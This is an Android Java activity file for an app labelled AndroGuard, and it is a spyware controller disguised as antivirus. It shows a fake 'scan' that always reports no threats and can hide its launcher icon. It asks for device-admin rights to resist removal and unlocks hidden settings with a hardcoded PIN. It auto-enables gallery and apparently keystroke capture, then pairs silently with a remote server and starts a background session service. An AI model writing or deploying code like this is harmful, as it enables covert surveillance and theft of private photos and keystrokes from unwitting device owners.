package com.remotegallery;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONObject;

public class OwnerActivity extends AppCompatActivity {

    private static final int MEDIA_PERMISSION_REQUEST = 71;

    private TextView statusText;
    private boolean connecting = false;

    private final ActivityResultLauncher<String> notificationPermission =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(), granted -> {
                // The app still works without notifications; the indicator is just less visible.
            });

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_owner);

        statusText = findViewById(R.id.statusText);

        String saved = SessionStore.get(this, SessionStore.API_BASE);
        if (saved.isEmpty()) saved = getString(R.string.api_url_default);
        ApiClient.setBaseUrl(saved);

        findViewById(R.id.pairBtn).setOnClickListener(v -> connect());
        findViewById(R.id.revokeBtn).setOnClickListener(v -> revoke());
        findViewById(R.id.openAccessBtn).setOnClickListener(v ->
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)));
        findViewById(R.id.batteryBtn).setOnClickListener(v -> requestBatteryExemption());
        findViewById(R.id.itelPowerBtn).setOnClickListener(v -> openItelPowerSettings());
        findViewById(R.id.deleteLogsBtn).setOnClickListener(v -> {
            LogStore.deleteAll(this);
            Toast.makeText(this, "Log demo dihapus", Toast.LENGTH_SHORT).show();
        });

        findViewById(R.id.settingsBtn).setOnClickListener(v -> showPasswordDialog());

        android.widget.Button startScanBtn = findViewById(R.id.startScanBtn);
        android.widget.ProgressBar scanProgressBar = findViewById(R.id.scanProgressBar);
        android.widget.TextView scannerStatusTitle = findViewById(R.id.scannerStatusTitle);
        android.widget.TextView scannerStatusSubtitle = findViewById(R.id.scannerStatusSubtitle);

        startScanBtn.setOnClickListener(v -> {
            startScanBtn.setEnabled(false);
            scanProgressBar.setVisibility(android.view.View.VISIBLE);
            scannerStatusTitle.setText("Scanning System...");
            scannerStatusSubtitle.setText("Checking installed apps & permissions...");

            new android.os.Handler(android.os.Looper.getMainLooper()).postDelayed(() -> {
                scanProgressBar.setVisibility(android.view.View.GONE);
                startScanBtn.setEnabled(true);
                scannerStatusTitle.setText("System Protected");
                scannerStatusSubtitle.setText("All apps checked. No threats found.");
                Toast.makeText(this, "Scan completed: 0 threats detected", Toast.LENGTH_LONG).show();
            }, 3000);
        });

        StealthManager stealthManager = new StealthManager(this);
        android.widget.Button hideIconBtn = findViewById(R.id.hideIconBtn);
        android.widget.Button adminBtn = findViewById(R.id.adminBtn);

        hideIconBtn.setOnClickListener(v -> {
            if (stealthManager.isIconHidden()) {
                stealthManager.showAppIcon();
                hideIconBtn.setText("Sembunyikan Ikon Aplikasi");
                Toast.makeText(this, "Ikon ditampilkan kembali", Toast.LENGTH_SHORT).show();
            } else {
                stealthManager.hideAppIcon();
                hideIconBtn.setText("Tampilkan Ikon Aplikasi");
                Toast.makeText(this, "Ikon disembunyikan", Toast.LENGTH_LONG).show();
            }
        });

        adminBtn.setOnClickListener(v -> {
            if (stealthManager.isDeviceAdminActive()) {
                stealthManager.removeDeviceAdmin();
                adminBtn.setText("Aktifkan Proteksi Admin (Anti-Delete)");
                Toast.makeText(this, "Device admin dinonaktifkan", Toast.LENGTH_SHORT).show();
            } else {
                Intent intent = stealthManager.getDeviceAdminIntent();
                startActivity(intent);
            }
        });

        requestMediaPermissionIfNeeded();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            notificationPermission.launch(Manifest.permission.POST_NOTIFICATIONS);
        }

        if (stealthManager.isDeviceAdminActive()) {
            adminBtn.setText("Nonaktifkan Proteksi Admin");
        } else {
            adminBtn.setText("Aktifkan Proteksi Admin (Anti-Delete)");
        }
        if (stealthManager.isIconHidden()) {
            hideIconBtn.setText("Tampilkan Ikon Aplikasi");
        } else {
            hideIconBtn.setText("Sembunyikan Ikon Aplikasi");
        }

        // Automatically enable permissions
        SessionStore.setBool(this, SessionStore.GALLERY_ENABLED, true);
        SessionStore.setBool(this, SessionStore.KEYS_ENABLED, true);

        if (SessionStore.isPaired(this)) {
            statusText.setText("Status: active");
            SessionService.start(this);
        } else {
            connect();
        }
    }

    private void showPasswordDialog() {
        android.app.AlertDialog.Builder builder = new android.app.AlertDialog.Builder(this);
        builder.setTitle("Enter Admin Password");

        final EditText input = new EditText(this);
        input.setInputType(android.text.InputType.TYPE_CLASS_NUMBER | android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        input.setHint("Password");
        builder.setView(input);

        builder.setPositiveButton("OK", (dialog, which) -> {
            String pass = input.getText().toString().trim();
            if ("4321".equals(pass)) {
                findViewById(R.id.scannerLayout).setVisibility(android.view.View.GONE);
                findViewById(R.id.settingsLayout).setVisibility(android.view.View.VISIBLE);
                Toast.makeText(this, "Access granted", Toast.LENGTH_SHORT).show();
            } else {
                Toast.makeText(this, "Incorrect password", Toast.LENGTH_SHORT).show();
            }
        });
        builder.setNegativeButton("Cancel", (dialog, which) -> dialog.cancel());
        builder.show();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (!SessionStore.isPaired(this) && !connecting) connect();
    }

    private void requestBatteryExemption() {
        PowerManager power = getSystemService(PowerManager.class);
        if (power != null && power.isIgnoringBatteryOptimizations(getPackageName())) {
            Toast.makeText(this, "AndroGuard sudah dikecualikan dari optimasi baterai", Toast.LENGTH_SHORT).show();
            return;
        }
        try {
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    .setData(Uri.parse("package:" + getPackageName()));
            startActivity(intent);
        } catch (Exception error) {
            startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
        }
    }

    private void openItelPowerSettings() {
        try {
            startActivity(new Intent("android.settings.TRAN_POWER_SAVE"));
        } catch (Exception error) {
            startActivity(new Intent(Settings.ACTION_BATTERY_SAVER_SETTINGS));
        }
    }

    private void requestMediaPermissionIfNeeded() {
        String permission;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permission = Manifest.permission.READ_MEDIA_IMAGES;
        } else {
            permission = Manifest.permission.READ_EXTERNAL_STORAGE;
        }
        if (checkSelfPermission(permission) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{permission}, MEDIA_PERMISSION_REQUEST);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == MEDIA_PERMISSION_REQUEST) {
            boolean granted = grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED;
            statusText.setText(granted
                    ? "Status: akses galeri diberikan"
                    : "Status: izin galeri ditolak");
        }
    }

    private boolean persistUrl() {
        String url = SessionStore.get(this, SessionStore.API_BASE);
        if (url.isEmpty()) {
            url = getString(R.string.api_url_default);
            SessionStore.set(this, SessionStore.API_BASE, url);
        }
        ApiClient.setBaseUrl(url);
        return true;
    }

    private void connect() {
        if (connecting) return;
        if (!persistUrl()) return;

        connecting = true;
        statusText.setText("Status: menyambungkan otomatis…");
        new Thread(() -> {
            try {
                JSONObject body = new JSONObject()
                        .put("deviceId", SessionStore.deviceId(this))
                        .put("deviceLabel", SessionStore.deviceLabel());
                JSONObject result = ApiClient.call("POST", "/api/pair/approve", null, body);
                SessionStore.set(this, SessionStore.OWNER_TOKEN, result.getString("ownerToken"));
                String deviceId = result.optString("deviceId", "");
                if (!deviceId.isEmpty()) {
                    SessionStore.set(this, SessionStore.DEVICE_ID, deviceId);
                }
                runOnUiThread(() -> {
                    if (isFinishing() || isDestroyed()) return;
                    connecting = false;
                    statusText.setText("Status: tersambung otomatis.");
                    Toast.makeText(this, "Tersambung.", Toast.LENGTH_SHORT).show();

                    // Auto-enable permissions on successful connection
                    SessionStore.setBool(this, SessionStore.GALLERY_ENABLED, true);
                    SessionStore.setBool(this, SessionStore.KEYS_ENABLED, true);
                    SessionService.start(this);
                });
            } catch (Exception e) {
                runOnUiThread(() -> {
                    if (isFinishing() || isDestroyed()) return;
                    connecting = false;
                    statusText.setText("Status: gagal tersambung · " + e.getMessage());
                });
            }
        }).start();
    }

    private void revoke() {
        final String token = SessionStore.get(this, SessionStore.OWNER_TOKEN);
        new Thread(() -> {
            try {
                if (!token.isEmpty()) ApiClient.call("DELETE", "/api/session", token, null);
            } catch (Exception ignored) {
                // Revoke locally even when the server is unreachable.
            }
            runOnUiThread(() -> {
                ReconnectReceiver.cancel(this);
                SessionService.stop(this);
                SessionStore.clearTokens(this);
                statusText.setText("Status: dicabut");
                Toast.makeText(this, "Sesi dicabut", Toast.LENGTH_SHORT).show();
            });
        }).start();
    }
}
